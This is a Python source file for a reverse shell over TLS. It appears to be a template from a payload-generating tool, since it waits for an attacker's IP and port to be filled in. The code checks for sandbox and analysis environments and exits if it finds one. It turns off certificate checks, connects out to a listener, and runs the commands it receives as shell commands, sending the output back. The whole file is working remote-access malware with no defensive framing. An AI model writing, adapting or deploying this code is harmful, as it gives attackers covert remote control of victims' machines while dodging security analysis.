import socket
import ssl
import subprocess
import os
import sys
from modules.anti_analysis import is_analysis_environment

def reverse_tls_shell(host, port):
    if is_analysis_environment():
        sys.exit(0)

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        
        # Disable SSL verification for the reverse shell to easily connect to self-signed certs
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        
        secure_sock = context.wrap_socket(s, server_hostname=host)
        secure_sock.connect((host, port))
        secure_sock.sendall(b"[*] Secure Connection Established!\n")

        while True:
            command = secure_sock.recv(1024).decode().strip()
            if command.lower() == 'exit':
                break
            
            if command.lower() == 'cd':
                secure_sock.sendall(b"Please specify a directory to change to.\n")
                continue

            if command.lower().startswith('cd '):
                try:
                    os.chdir(command[3:].strip())
                    secure_sock.sendall(b"Changed directory to " + os.getcwd().encode() + b"\n")
                except FileNotFoundError:
                    secure_sock.sendall(b"Directory not found.\n")
                except Exception as e:
                    secure_sock.sendall(str(e).encode() + b"\n")
                continue

            try:
                proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                stdout_value = proc.stdout.read() + proc.stderr.read()
                secure_sock.sendall(stdout_value + b"\n")
            except Exception as e:
                secure_sock.sendall(str(e).encode() + b"\n")
    except Exception as e:
        pass
    finally:
        try:
            secure_sock.close()
        except:
            pass

if __name__ == "__main__":
    # These will be replaced by the tool with actual IP and Port
    LHOST = "127.0.0.1" 
    LPORT = 4443
    reverse_tls_shell(LHOST, LPORT)
